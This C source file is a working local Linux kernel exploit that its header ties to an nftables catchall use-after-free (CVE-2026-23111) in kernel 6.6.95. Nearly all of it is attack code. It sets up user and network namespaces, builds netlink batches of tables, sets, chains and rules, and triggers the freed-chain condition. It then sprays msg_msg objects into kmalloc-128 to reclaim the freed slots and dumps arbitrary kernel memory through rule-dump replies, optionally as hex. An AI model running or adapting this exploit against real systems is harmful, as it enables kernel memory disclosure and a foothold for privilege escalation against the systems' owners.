/*
 * Fast multi-stream nftables arbitrary-read dumper for kernel 6.6.95
 * Based on poc/exploit_61.c (CVE-2026-23111 catchall UAF).
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <endian.h>
#include <err.h>
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <linux/netfilter.h>
#include <linux/netfilter/nf_tables.h>
#include <linux/netfilter/nfnetlink.h>
#include <linux/netlink.h>
#include <net/if.h>
#include <netinet/in.h>
#include <sched.h>
#include <sys/ioctl.h>
#include <sys/ipc.h>
#include <sys/mman.h>
#include <sys/msg.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/time.h>
#include <sys/wait.h>
#include <time.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#include "markers.h"

#ifndef NFT_MSG_GETRULE
#define NFT_MSG_GETRULE 7
#endif

#define NFT_CHAIN_NAME 88
#define MSG_TEXT_SZ 80
#define MSG_PTR_OFF 40
#define MAX_SPRAY 190

struct nlbuf { char *data; int len; int cap; };
static void nlbuf_init(struct nlbuf *b, int cap) {
    b->data = calloc(1, cap); b->cap = cap; b->len = 0;
    if (!b->data) err(1, "calloc");
}
static void nb_need(struct nlbuf *b, int n) {
    if (b->len + n + 256 > b->cap) {
        int nc = b->cap * 2; while (b->len + n + 256 > nc) nc *= 2;
        b->data = realloc(b->data, nc);
        if (!b->data) err(1, "realloc");
        memset(b->data + b->cap, 0, nc - b->cap); b->cap = nc;
    }
}
static void batch_begin(struct nlbuf *b, uint32_t *seq) {
    nb_need(b, 64);
    struct nlmsghdr *nlh = (void*)(b->data + b->len);
    struct nfgenmsg *nfg;
    nlh->nlmsg_len = NLMSG_LENGTH(sizeof(*nfg));
    nlh->nlmsg_type = NFNL_MSG_BATCH_BEGIN; nlh->nlmsg_flags = NLM_F_REQUEST;
    nlh->nlmsg_seq = (*seq)++;
    nfg = NLMSG_DATA(nlh); nfg->nfgen_family = AF_UNSPEC;
    nfg->version = NFNETLINK_V0; nfg->res_id = NFNL_SUBSYS_NFTABLES;
    b->len += NLMSG_ALIGN(nlh->nlmsg_len);
}
static void batch_end(struct nlbuf *b, uint32_t *seq) {
    nb_need(b, 64);
    struct nlmsghdr *nlh = (void*)(b->data + b->len);
    struct nfgenmsg *nfg;
    nlh->nlmsg_len = NLMSG_LENGTH(sizeof(*nfg));
    nlh->nlmsg_type = NFNL_MSG_BATCH_END; nlh->nlmsg_flags = NLM_F_REQUEST;
    nlh->nlmsg_seq = (*seq)++;
    nfg = NLMSG_DATA(nlh); nfg->nfgen_family = AF_UNSPEC;
    nfg->version = NFNETLINK_V0; nfg->res_id = NFNL_SUBSYS_NFTABLES;
    b->len += NLMSG_ALIGN(nlh->nlmsg_len);
}
static struct nlmsghdr *nft_begin(struct nlbuf *b, uint16_t t, uint16_t f,
                                   uint8_t fam, uint32_t *seq) {
    nb_need(b, 256);
    struct nlmsghdr *nlh = (void*)(b->data + b->len); struct nfgenmsg *nfg;
    nlh->nlmsg_len = NLMSG_LENGTH(sizeof(*nfg));
    nlh->nlmsg_type = (NFNL_SUBSYS_NFTABLES << 8) | t;
    nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK | f; nlh->nlmsg_seq = (*seq)++;
    nfg = NLMSG_DATA(nlh); nfg->nfgen_family = fam;
    nfg->version = NFNETLINK_V0; nfg->res_id = 0;
    return nlh;
}
static void nft_end(struct nlbuf *b, struct nlmsghdr *nlh) {
    b->len += NLMSG_ALIGN(nlh->nlmsg_len);
}
static void nla_add(struct nlmsghdr *nlh, uint16_t type, const void *data, uint16_t len) {
    struct nlattr *nla = (void*)((char*)nlh + NLMSG_ALIGN(nlh->nlmsg_len));
    nla->nla_type = type; nla->nla_len = NLA_HDRLEN + len;
    if (data && len) memcpy((char*)nla + NLA_HDRLEN, data, len);
    nlh->nlmsg_len = NLMSG_ALIGN(nlh->nlmsg_len) + NLA_ALIGN(nla->nla_len);
}
static void nla_add_str(struct nlmsghdr *nlh, uint16_t t, const char *s) {
    nla_add(nlh, t, s, strlen(s) + 1);
}
static void nla_add_u32(struct nlmsghdr *nlh, uint16_t t, uint32_t v) {
    v = htonl(v); nla_add(nlh, t, &v, 4);
}
static int nla_nest_start(struct nlmsghdr *nlh, uint16_t type) {
    int off = NLMSG_ALIGN(nlh->nlmsg_len);
    struct nlattr *nla = (void*)((char*)nlh + off);
    nla->nla_type = type | NLA_F_NESTED; nla->nla_len = NLA_HDRLEN;
    nlh->nlmsg_len = off + NLA_HDRLEN; return off;
}
static void nla_nest_end(struct nlmsghdr *nlh, int off) {
    struct nlattr *nla = (void*)((char*)nlh + off);
    nla->nla_len = NLMSG_ALIGN(nlh->nlmsg_len) - off;
}
static void write_file(const char *path, const char *data) {
    int fd = open(path, O_WRONLY);
    if (fd >= 0) { (void)write(fd, data, strlen(data)); close(fd); }
}
static void setup_ns(void) {
    uid_t uid = getuid(); gid_t gid = getgid();
    char buf[256];
    if (unshare(CLONE_NEWUSER | CLONE_NEWNET) < 0) err(1, "unshare");
    write_file("/proc/self/setgroups", "deny");
    snprintf(buf, sizeof(buf), "0 %d 1", uid); write_file("/proc/self/uid_map", buf);
    snprintf(buf, sizeof(buf), "0 %d 1", gid); write_file("/proc/self/gid_map", buf);
}
static void nl_send(int fd, struct nlbuf *b) {
    struct sockaddr_nl sa = { .nl_family = AF_NETLINK };
    if (sendto(fd, b->data, b->len, 0, (struct sockaddr*)&sa, sizeof(sa)) < 0)
        err(1, "sendto");
}
static int nl_drain(int fd) {
    char rbuf[65536]; ssize_t n; int last_err = 0;
    for (;;) {
        n = recv(fd, rbuf, sizeof(rbuf), MSG_DONTWAIT);
        if (n <= 0) break;
        struct nlmsghdr *h = (struct nlmsghdr*)rbuf;
        int rem = n;
        while (NLMSG_OK(h, (unsigned int)rem)) {
            if (h->nlmsg_type == NLMSG_ERROR) {
                struct nlmsgerr *e = NLMSG_DATA(h);
                if (e->error != 0) last_err = e->error;
            }
            h = NLMSG_NEXT(h, rem);
        }
    }
    return last_err;
}

static struct nlattr *find_attr(void *base, int len, uint16_t t) {
    struct nlattr *a = base;
    while (len >= (int)NLA_HDRLEN) {
        int alen = a->nla_len;
        if (alen < (int)NLA_HDRLEN || alen > len) break;
        if ((a->nla_type & NLA_TYPE_MASK) == t) return a;
        int step = NLA_ALIGN(alen);
        len -= step; a = (void*)((char*)a + step);
    }
    return NULL;
}
#define ATTR_DATA(a) ((void*)((char*)(a) + NLA_HDRLEN))
#define ATTR_PLEN(a) ((int)((a)->nla_len - NLA_HDRLEN))

static const char *TABLE = "lk_table";
static const char *BCHAIN = "base_chain";
static uint8_t g_family = NFPROTO_IPV4;

typedef void (*rule_cb_t)(uint64_t handle, const uint8_t *name, int nlen, void *arg);
static int getrule_dump(int nf, uint32_t *seq, rule_cb_t cb, void *arg) {
    struct nlbuf b; nlbuf_init(&b, 4096);
    struct nlmsghdr *nlh = nft_begin(&b, NFT_MSG_GETRULE, NLM_F_DUMP, g_family, seq);
    nla_add_str(nlh, NFTA_RULE_TABLE, TABLE);
    nla_add_str(nlh, NFTA_RULE_CHAIN, BCHAIN);
    nft_end(&b, nlh);
    nl_send(nf, &b);
    free(b.data);

    char *rbuf = malloc(1 << 20);
    if (!rbuf) err(1, "malloc rbuf");
    int nrule = 0, err = 0, done = 0;
    for (;;) {
        ssize_t n = recv(nf, rbuf, 1 << 20, 0);
        if (n <= 0) { err = n ? -errno : -EIO; break; }
        struct nlmsghdr *h = (struct nlmsghdr*)rbuf;
        int rem = n;
        while (NLMSG_OK(h, (unsigned int)rem)) {
            if (h->nlmsg_type == NLMSG_DONE) { done = 1; break; }
            if (h->nlmsg_type == NLMSG_ERROR) {
                struct nlmsgerr *e = NLMSG_DATA(h);
                if (e->error) err = e->error;
                done = 1; break;
            }
            void *attrs = (char*)NLMSG_DATA(h) + sizeof(struct nfgenmsg);
            int alen = h->nlmsg_len - NLMSG_LENGTH(sizeof(struct nfgenmsg));
            struct nlattr *ha = find_attr(attrs, alen, NFTA_RULE_HANDLE);
            uint64_t handle = 0;
            if (ha && ATTR_PLEN(ha) >= 8) {
                uint64_t be; memcpy(&be, ATTR_DATA(ha), 8);
                handle = be64toh(be);
            }
            struct nlattr *exprs = find_attr(attrs, alen, NFTA_RULE_EXPRESSIONS);
            if (exprs) {
                struct nlattr *el = find_attr(ATTR_DATA(exprs), ATTR_PLEN(exprs), NFTA_LIST_ELEM);
                if (el) {
                    struct nlattr *ed = find_attr(ATTR_DATA(el), ATTR_PLEN(el), NFTA_EXPR_DATA);
                    if (ed) {
                        struct nlattr *idata = find_attr(ATTR_DATA(ed), ATTR_PLEN(ed), 2);
                        if (idata) {
                            struct nlattr *verd = find_attr(ATTR_DATA(idata), ATTR_PLEN(idata), 2);
                            if (verd) {
                                struct nlattr *cn = find_attr(ATTR_DATA(verd), ATTR_PLEN(verd), 2);
                                if (cn) cb(handle, ATTR_DATA(cn), ATTR_PLEN(cn), arg);
                            }
                        }
                    }
                }
            }
            nrule++;
            h = NLMSG_NEXT(h, rem);
        }
        if (done) break;
    }
    free(rbuf);
    if (err) fprintf(stderr, "[!] getrule_dump err=%d\n", err);
    return err ? err : nrule;
}

static int g_ns;
static char **g_tnames;
static uint64_t *g_handles;
static int stream_of_handle(uint64_t h) {
    for (int i = 0; i < g_ns; i++) if (g_handles[i] == h) return i;
    return -1;
}
static void pre_cb(uint64_t handle, const uint8_t *name, int nlen, void *arg) {
    (void)arg;
    for (int i = 0; i < g_ns; i++) {
        int l = strlen(g_tnames[i]) + 1;
        if (nlen == l && memcmp(name, g_tnames[i], l) == 0) {
            g_handles[i] = handle;
            return;
        }
    }
}

static uint64_t now_ms(void) {
    struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}
static uint64_t now_us(void) {
    struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000 + ts.tv_nsec / 1000;
}

struct msgbuf80 { long mtype; unsigned char mtext[MSG_TEXT_SZ]; };
static void msg_make_ptr(struct msgbuf80 *m, long mtype, uint64_t ptr) {
    memset(m, 0, sizeof(*m));
    m->mtype = mtype;
    memcpy(m->mtext + MSG_PTR_OFF, &ptr, 8);
}
static void msg_update(int qid, long mtype, uint64_t ptr) {
    struct msgbuf80 r, m;
    ssize_t n = msgrcv(qid, &r, MSG_TEXT_SZ, mtype, 0);
    if (n < 0) err(1, "msgrcv mtype=%ld", mtype);
    msg_make_ptr(&m, mtype, ptr);
    if (msgsnd(qid, &m, MSG_TEXT_SZ, 0) < 0) err(1, "msgsnd mtype=%ld", mtype);
}

struct map_ctx { int *smid; int sprayed; };
static void map_cb(uint64_t handle, const uint8_t *name, int nlen, void *arg) {
    struct map_ctx *c = arg;
    int s = stream_of_handle(handle);
    if (s < 0 || c->smid[s]) return;
    for (int j = 0; j < c->sprayed; j++) {
        int l = strlen(g_markers[j].s) + 1;
        if (nlen == l && memcmp(name, g_markers[j].s, l) == 0) {
            c->smid[s] = j + 1;
            return;
        }
    }
}

struct verify_ctx { uint64_t handle; const char *s; int l; int ok; };
static void verify_cb(uint64_t handle, const uint8_t *name, int nlen, void *arg) {
    struct verify_ctx *c = arg;
    if (handle == c->handle && nlen == c->l && memcmp(name, c->s, c->l) == 0)
        c->ok = 1;
}

struct round_ctx {
    uint8_t *out;
    uint64_t dump_base;
    uint64_t *target;
    uint64_t *seg_end;
    int *active;
    int *seen;
    int *badlen;
    int K;
    uint64_t total_read;
    int maxlen;
};
static void round_cb(uint64_t handle, const uint8_t *name, int nlen, void *arg) {
    struct round_ctx *c = arg;
    int s = stream_of_handle(handle);
    if (s < 0 || !c->active[s] || c->seen[s]) return;
    c->seen[s] = 1;
    if (nlen <= 0) { c->badlen[s]++; return; }
    uint64_t t = c->target[s];
    if (t < c->dump_base) return;
    uint64_t off = t - c->dump_base;
    uint64_t avail = c->seg_end[s] > t ? c->seg_end[s] - t : 0;
    uint64_t cp = (uint64_t)nlen < avail ? (uint64_t)nlen : avail;
    if (off + cp <= (uint64_t)(c->seg_end[s] - c->dump_base) && off < (1ULL<<40)) {
        memcpy(c->out + off, name, cp);
    }
    c->target[s] = t + (uint64_t)nlen;
    c->total_read += (uint64_t)nlen;
    if (nlen > c->maxlen) c->maxlen = nlen;
}

static uint64_t fnv1a(const uint8_t *p, size_t n) {
    uint64_t h = 1469598103934665603ULL;
    for (size_t i = 0; i < n; i++) { h ^= p[i]; h *= 1099511628211ULL; }
    return h;
}

int main(void) {
    setbuf(stdout, NULL); setbuf(stderr, NULL);
    int K = getenv("NSTREAM") ? atoi(getenv("NSTREAM")) : 8;
    int SPRAY = getenv("SPRAY") ? atoi(getenv("SPRAY")) : K;
    if (K < 1 || K > 64) errx(1, "bad NSTREAM");
    if (SPRAY < K || SPRAY > MAX_SPRAY) errx(1, "bad SPRAY");
    uint64_t dump_base = getenv("DUMP_BASE") ? strtoull(getenv("DUMP_BASE"), NULL, 0) : 0xffffffff81000000ULL;
    uint64_t dump_len = getenv("DUMP_LEN") ? strtoull(getenv("DUMP_LEN"), NULL, 0) : 4096;
    int outhex = getenv("OUTHEX") ? atoi(getenv("OUTHEX")) : 0;
    uint64_t kbase = getenv("KBASE") ? strtoull(getenv("KBASE"), NULL, 0) : 0xffffffff81000000ULL;
    g_ns = K;

    printf("[*] fastdump K=%d SPRAY=%d base=%016llx len=%llu\n", K, SPRAY,
           (unsigned long long)dump_base, (unsigned long long)dump_len);
    cpu_set_t cs; CPU_ZERO(&cs); CPU_SET(0, &cs);
    sched_setaffinity(0, sizeof(cs), &cs);
    prctl(PR_SET_NAME, "nftfast", 0, 0, 0);
    setup_ns();
    int nf = socket(AF_NETLINK, SOCK_RAW, NETLINK_NETFILTER);
    if (nf < 0) err(1, "socket");
    int rcvbuf = 4 << 20;
    setsockopt(nf, SOL_SOCKET, SO_RCVBUF, &rcvbuf, sizeof(rcvbuf));
    struct sockaddr_nl sa = { .nl_family = AF_NETLINK };
    if (bind(nf, (struct sockaddr*)&sa, sizeof(sa)) < 0) err(1, "bind");
    struct timeval tv = { .tv_sec = 2 }; setsockopt(nf, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    uint32_t seq = 0;

    g_tnames = calloc(K, sizeof(char*));
    g_handles = calloc(K, sizeof(uint64_t));
    for (int i = 0; i < K; i++) {
        g_tnames[i] = malloc(64);
        snprintf(g_tnames[i], 64, "V%030d", i);
    }
    int qid = msgget(IPC_PRIVATE, IPC_CREAT | 0600);
    if (qid < 0) err(1, "msgget");

    struct nlbuf b; nlbuf_init(&b, 1 << 20);
    struct nlmsghdr *nlh;
    batch_begin(&b, &seq);
    nlh = nft_begin(&b, NFT_MSG_NEWTABLE, NLM_F_CREATE, g_family, &seq);
    nla_add_str(nlh, NFTA_TABLE_NAME, TABLE); nft_end(&b, nlh);
    nlh = nft_begin(&b, NFT_MSG_NEWCHAIN, NLM_F_CREATE, g_family, &seq);
    nla_add_str(nlh, NFTA_CHAIN_TABLE, TABLE);
    nla_add_str(nlh, NFTA_CHAIN_NAME, BCHAIN);
    { int hk = nla_nest_start(nlh, NFTA_CHAIN_HOOK);
      nla_add_u32(nlh, NFTA_HOOK_HOOKNUM, NF_INET_LOCAL_OUT);
      nla_add_u32(nlh, NFTA_HOOK_PRIORITY, 0); nla_nest_end(nlh, hk); }
    nla_add_str(nlh, NFTA_CHAIN_TYPE, "filter");
    nla_add_u32(nlh, NFTA_CHAIN_POLICY, NF_ACCEPT);
    nft_end(&b, nlh);
    for (int i = 0; i < K; i++) {
        char mn[32]; snprintf(mn, sizeof(mn), "m%03d", i);
        nlh = nft_begin(&b, NFT_MSG_NEWSET, NLM_F_CREATE, g_family, &seq);
        nla_add_str(nlh, NFTA_SET_TABLE, TABLE);
        nla_add_str(nlh, NFTA_SET_NAME, mn);
        nla_add_u32(nlh, NFTA_SET_KEY_TYPE, 13);
        nla_add_u32(nlh, NFTA_SET_KEY_LEN, 4);
        nla_add_u32(nlh, NFTA_SET_FLAGS, NFT_SET_MAP);
        nla_add_u32(nlh, NFTA_SET_DATA_TYPE, 0xffffff00U);
        nla_add_u32(nlh, NFTA_SET_DATA_LEN, 4);
        nla_add_u32(nlh, NFTA_SET_ID, 7 + i);
        nft_end(&b, nlh);
    }
    for (int i = 0; i < K; i++) {
        nlh = nft_begin(&b, NFT_MSG_NEWCHAIN, NLM_F_CREATE, g_family, &seq);
        nla_add_str(nlh, NFTA_CHAIN_TABLE, TABLE);
        nla_add_str(nlh, NFTA_CHAIN_NAME, g_tnames[i]); nft_end(&b, nlh);
    }
    {
        unsigned char fbu[192]; memset(fbu, 0, sizeof(fbu));
        nlh = nft_begin(&b, NFT_MSG_NEWTABLE, NLM_F_CREATE, g_family, &seq);
        nla_add_str(nlh, NFTA_TABLE_NAME, "fb");
        nla_add(nlh, NFTA_TABLE_USERDATA, fbu, sizeof(fbu));
        nft_end(&b, nlh);
    }
    batch_end(&b, &seq);
    nl_send(nf, &b);
    { int rc = nl_drain(nf); if (rc) errx(1, "phase1 rc=%d", rc); }
    usleep(10000);

    b.len = 0; batch_begin(&b, &seq);
    for (int i = 0; i < K; i++) {
        char mn[32]; snprintf(mn, sizeof(mn), "m%03d", i);
        nlh = nft_begin(&b, NFT_MSG_NEWSETELEM, NLM_F_CREATE, g_family, &seq);
        nla_add_str(nlh, NFTA_SET_ELEM_LIST_TABLE, TABLE);
        nla_add_str(nlh, NFTA_SET_ELEM_LIST_SET, mn);
        { int elems = nla_nest_start(nlh, NFTA_SET_ELEM_LIST_ELEMENTS);
          int elem  = nla_nest_start(nlh, NFTA_LIST_ELEM);
          nla_add_u32(nlh, NFTA_SET_ELEM_FLAGS, NFT_SET_ELEM_CATCHALL);
          { int data = nla_nest_start(nlh, NFTA_SET_ELEM_DATA);
            int verd = nla_nest_start(nlh, NFTA_DATA_VERDICT);
            nla_add_u32(nlh, 1, (uint32_t)NFT_GOTO);
            nla_add_str(nlh, 2, g_tnames[i]);
            nla_nest_end(nlh, verd); nla_nest_end(nlh, data); }
          nla_nest_end(nlh, elem); nla_nest_end(nlh, elems); }
        nft_end(&b, nlh);
    }
    batch_end(&b, &seq);
    nl_send(nf, &b);
    { int rc = nl_drain(nf); if (rc) errx(1, "phase2 rc=%d", rc); }
    usleep(10000);

    b.len = 0; batch_begin(&b, &seq);
    for (int i = 0; i < K; i++) {
        nlh = nft_begin(&b, NFT_MSG_NEWRULE, NLM_F_APPEND|NLM_F_CREATE, g_family, &seq);
        nla_add_str(nlh, NFTA_RULE_TABLE, TABLE);
        nla_add_str(nlh, NFTA_RULE_CHAIN, BCHAIN);
        { int exprs = nla_nest_start(nlh, NFTA_RULE_EXPRESSIONS);
          int expr  = nla_nest_start(nlh, NFTA_LIST_ELEM);
          nla_add_str(nlh, NFTA_EXPR_NAME, "immediate");
          { int d  = nla_nest_start(nlh, NFTA_EXPR_DATA);
            nla_add_u32(nlh, 1, 0);
            { int dd = nla_nest_start(nlh, 2);
              int v  = nla_nest_start(nlh, 2);
              nla_add_u32(nlh, 1, (uint32_t)NFT_GOTO);
              nla_add_str(nlh, 2, g_tnames[i]);
              nla_nest_end(nlh, v); nla_nest_end(nlh, dd); }
            nla_nest_end(nlh, d); }
          nla_nest_end(nlh, expr); nla_nest_end(nlh, exprs); }
        nft_end(&b, nlh);
    }
    batch_end(&b, &seq);
    nl_send(nf, &b);
    { int rc = nl_drain(nf); if (rc) errx(1, "phase3 rc=%d", rc); }
    usleep(10000);

    int rc = getrule_dump(nf, &seq, pre_cb, NULL);
    int nh = 0; for (int i = 0; i < K; i++) if (g_handles[i]) nh++;
    printf("[+] setup: rules=%d handles=%d/%d\n", rc, nh, K);
    if (nh != K) errx(1, "missing rule handles");

    /* Trigger */
    b.len = 0; batch_begin(&b, &seq);
    for (int i = 0; i < K; i++) {
        char mn[32]; snprintf(mn, sizeof(mn), "m%03d", i);
        nlh = nft_begin(&b, NFT_MSG_DELSET, 0, g_family, &seq);
        nla_add_str(nlh, NFTA_SET_TABLE, TABLE);
        nla_add_str(nlh, NFTA_SET_NAME, mn); nft_end(&b, nlh);
    }
    nlh = nft_begin(&b, NFT_MSG_NEWRULE, NLM_F_APPEND|NLM_F_CREATE, g_family, &seq);
    nla_add_str(nlh, NFTA_RULE_TABLE, TABLE);
    nla_add_str(nlh, NFTA_RULE_CHAIN, "__bogus__"); nft_end(&b, nlh);
    batch_end(&b, &seq);
    nl_send(nf, &b); nl_drain(nf);

    b.len = 0; batch_begin(&b, &seq);
    nlh = nft_begin(&b, NFT_MSG_NEWCHAIN, NLM_F_CREATE, g_family, &seq);
    nla_add_str(nlh, NFTA_CHAIN_TABLE, TABLE);
    nla_add_str(nlh, NFTA_CHAIN_NAME, "gcflip"); nft_end(&b, nlh);
    batch_end(&b, &seq);
    nl_send(nf, &b); nl_drain(nf);

    b.len = 0; batch_begin(&b, &seq);
    for (int i = 0; i < K; i++) {
        char mn[32]; snprintf(mn, sizeof(mn), "m%03d", i);
        nlh = nft_begin(&b, NFT_MSG_DELSET, 0, g_family, &seq);
        nla_add_str(nlh, NFTA_SET_TABLE, TABLE);
        nla_add_str(nlh, NFTA_SET_NAME, mn); nft_end(&b, nlh);
    }
    batch_end(&b, &seq);
    nl_send(nf, &b);
    rc = nl_drain(nf); if (rc) errx(1, "clean DELSET rc=%d", rc);

    b.len = 0; batch_begin(&b, &seq);
    for (int i = 0; i < K; i++) {
        nlh = nft_begin(&b, NFT_MSG_DELCHAIN, 0, g_family, &seq);
        nla_add_str(nlh, NFTA_CHAIN_TABLE, TABLE);
        nla_add_str(nlh, NFTA_CHAIN_NAME, g_tnames[i]); nft_end(&b, nlh);
    }
    batch_end(&b, &seq);
    nl_send(nf, &b);
    rc = nl_drain(nf); if (rc) errx(1, "DELCHAIN rc=%d", rc);
    printf("[+] chains freed\n");
    usleep(300000);

    /* Spray messages one at a time, checking after each allocation.  Stopping
     * as soon as the last stream is mapped keeps the slab containing the
     * victim chains as the CPU's active kmalloc-128 slab, so later
     * msgrcv+msgsnd updates LIFO-reuse the same slots. */
    int *stream_mid = calloc(K, sizeof(int));
    struct msgbuf80 m;
    int sprayed = 0;
    int mapped = 0;
    uint64_t t_spray = now_us();
    int last_mapped = 0;
    (void)SPRAY;
    while (sprayed < MAX_SPRAY && mapped < K) {
        int id = sprayed;
        uint64_t mptr = kbase + g_markers[id].off;
        msg_make_ptr(&m, id + 1, mptr);
        if (msgsnd(qid, &m, MSG_TEXT_SZ, 0) < 0) err(1, "msgsnd spray %d", id);
        sprayed++;
        struct map_ctx mc = { .smid = stream_mid, .sprayed = sprayed };
        getrule_dump(nf, &seq, map_cb, &mc);
        mapped = 0; for (int i = 0; i < K; i++) if (stream_mid[i]) mapped++;
        if (mapped != last_mapped) {
            printf("[*] spray=%d mapped=%d/%d\n", sprayed, mapped, K);
            last_mapped = mapped;
        }
        if ((sprayed & 7) == 0 && mapped < K) usleep(10000);
    }
    if (mapped < K) errx(1, "could not map all streams (%d/%d)", mapped, K);
    printf("[*] dispatch ready in %.1f ms\n", (now_us() - t_spray) / 1000.0);
    for (int i = 0; i < K; i++) {
        if (i < 8) printf("    stream %d handle=%llu mid=%d\n", i,
                          (unsigned long long)g_handles[i], stream_mid[i]);
    }

    /* Verify that each message can be updated in place.  Only streams whose
     * msg_msg lives in the CPU's current kmalloc-128 slab survive the test;
     * failed attempts are removed from the queue so they don't consume slots
     * in the active slab. */
    int *working = calloc(K, sizeof(int));
    int nworking = 0;
    for (int i = 0; i < K; i++) {
        int vid = 500 + i;
        if (vid >= N_MARKERS) errx(1, "marker index overflow");
        uint64_t vptr = kbase + g_markers[vid].off;
        msg_update(qid, stream_mid[i], vptr);
        struct verify_ctx vc = { .handle = g_handles[i],
                                 .s = g_markers[vid].s,
                                 .l = (int)strlen(g_markers[vid].s) + 1,
                                 .ok = 0 };
        getrule_dump(nf, &seq, verify_cb, &vc);
        if (vc.ok) {
            working[i] = 1; nworking++;
        } else {
            struct msgbuf80 r;
            if (msgrcv(qid, &r, MSG_TEXT_SZ, stream_mid[i], 0) < 0)
                err(1, "msgrcv cleanup");
            stream_mid[i] = 0;
        }
    }
    printf("[+] verified %d/%d streams updatable\n", nworking, K);
    if (!nworking) errx(1, "no updatable streams in current slab");

    /* Setup dump segments */
    uint8_t *out = calloc(1, dump_len + 64);
    if (!out) err(1, "calloc out");
    uint64_t *target = calloc(K, sizeof(uint64_t));
    uint64_t *seg_end = calloc(K, sizeof(uint64_t));
    int *active = calloc(K, sizeof(int));
    int *seen = calloc(K, sizeof(int));
    int *badlen = calloc(K, sizeof(int));
    int *finished = calloc(K, sizeof(int));
    int wj = 0;
    for (int i = 0; i < K; i++) {
        if (!working[i]) { finished[i] = 1; continue; }
        uint64_t s = dump_base + (dump_len * (uint64_t)wj) / (uint64_t)nworking;
        uint64_t e = dump_base + (dump_len * (uint64_t)(wj + 1)) / (uint64_t)nworking;
        wj++;
        target[i] = s; seg_end[i] = e;
        finished[i] = (target[i] >= seg_end[i]);
    }
    uint64_t safe_marker = kbase + g_markers[0].off;
    uint64_t t0 = now_us();
    uint64_t rounds = 0, bytes_covered = 0;
    struct round_ctx rctx;
    memset(&rctx, 0, sizeof(rctx));
    rctx.out = out; rctx.dump_base = dump_base; rctx.target = target;
    rctx.seg_end = seg_end; rctx.active = active; rctx.seen = seen;
    rctx.badlen = badlen; rctx.K = K;

    for (;;) {
        int any_active = 0;
        for (int i = 0; i < K; i++) {
            if (!working[i]) { active[i] = 0; continue; }
            if (finished[i]) { active[i] = 0; continue; }
            if (target[i] >= seg_end[i]) {
                msg_update(qid, stream_mid[i], safe_marker);
                finished[i] = 1; active[i] = 0;
                continue;
            }
            msg_update(qid, stream_mid[i], target[i]);
            active[i] = 1; any_active = 1; seen[i] = 0;
        }
        if (!any_active) break;
        struct round_ctx round_ctx_local = rctx;
        rc = getrule_dump(nf, &seq, round_cb, &round_ctx_local);
        if (rc < 0) { fprintf(stderr, "dump err at round %llu rc=%d\n", (unsigned long long)rounds, rc); break; }
        int missing = 0;
        for (int i = 0; i < K; i++) if (active[i] && !seen[i]) missing++;
        if (missing) {
            fprintf(stderr, "[!] round %llu missing %d replies, retrying dump\n", (unsigned long long)rounds, missing);
            int ok = 0;
            for (int tr = 0; tr < 4 && !ok; tr++) {
                memset(seen, 0, K * sizeof(int));
                rc = getrule_dump(nf, &seq, round_cb, &round_ctx_local);
                missing = 0; for (int i = 0; i < K; i++) if (active[i] && !seen[i]) missing++;
                if (!missing && rc >= 0) ok = 1;
                else fprintf(stderr, "    retry %d missing=%d rc=%d\n", tr, missing, rc);
            }
            if (!ok) { fprintf(stderr, "giving up at round %llu\n", (unsigned long long)rounds); break; }
        }
        rctx.total_read = round_ctx_local.total_read;
        rctx.maxlen = round_ctx_local.maxlen;
        rounds++;
        if ((rounds & 1023) == 0) {
            bytes_covered = 0;
            bytes_covered = 0;
            int wi = 0;
            for (int i = 0; i < K; i++) {
                if (!working[i]) continue;
                bytes_covered += target[i] - (dump_base + (dump_len * (uint64_t)wi) / (uint64_t)nworking);
                wi++;
            }
            printf("  .. round=%llu covered=%llu (%.1f ms)\n", (unsigned long long)rounds,
                   (unsigned long long)bytes_covered, (now_us() - t0) / 1000.0);
        }
        if (rounds > 5000000) { fprintf(stderr, "too many rounds\n"); break; }
    }
    uint64_t dt = now_us() - t0;
    for (int i = 0; i < K; i++) {
        if (target[i] < seg_end[i]) printf("    stream %d unfinished at %016llx < %016llx\n", i,
            (unsigned long long)target[i], (unsigned long long)seg_end[i]);
    }
    printf("[+] DONE rounds=%llu time_ms=%.1f bytes=%llu rate=%.1f KB/s hash=%016llx maxlen=%d\n",
           (unsigned long long)rounds, dt / 1000.0, (unsigned long long)dump_len,
           (double)dump_len * 1000000.0 / (double)(dt ? dt : 1) / 1024.0,
           (unsigned long long)fnv1a(out, dump_len), rctx.maxlen);
    printf("SHA256? no; FNV1A=%016llx\n", (unsigned long long)fnv1a(out, dump_len));
    if (outhex) {
        for (uint64_t i = 0; i < dump_len; i += 16) {
            printf("%016llx: ", (unsigned long long)(dump_base + i));
            for (uint64_t j = 0; j < 16 && i + j < dump_len; j++) printf("%02x", out[i + j]);
            printf("\n");
        }
    }
    printf("== FASTDUMP EXIT ==\n");
    return 0;
}
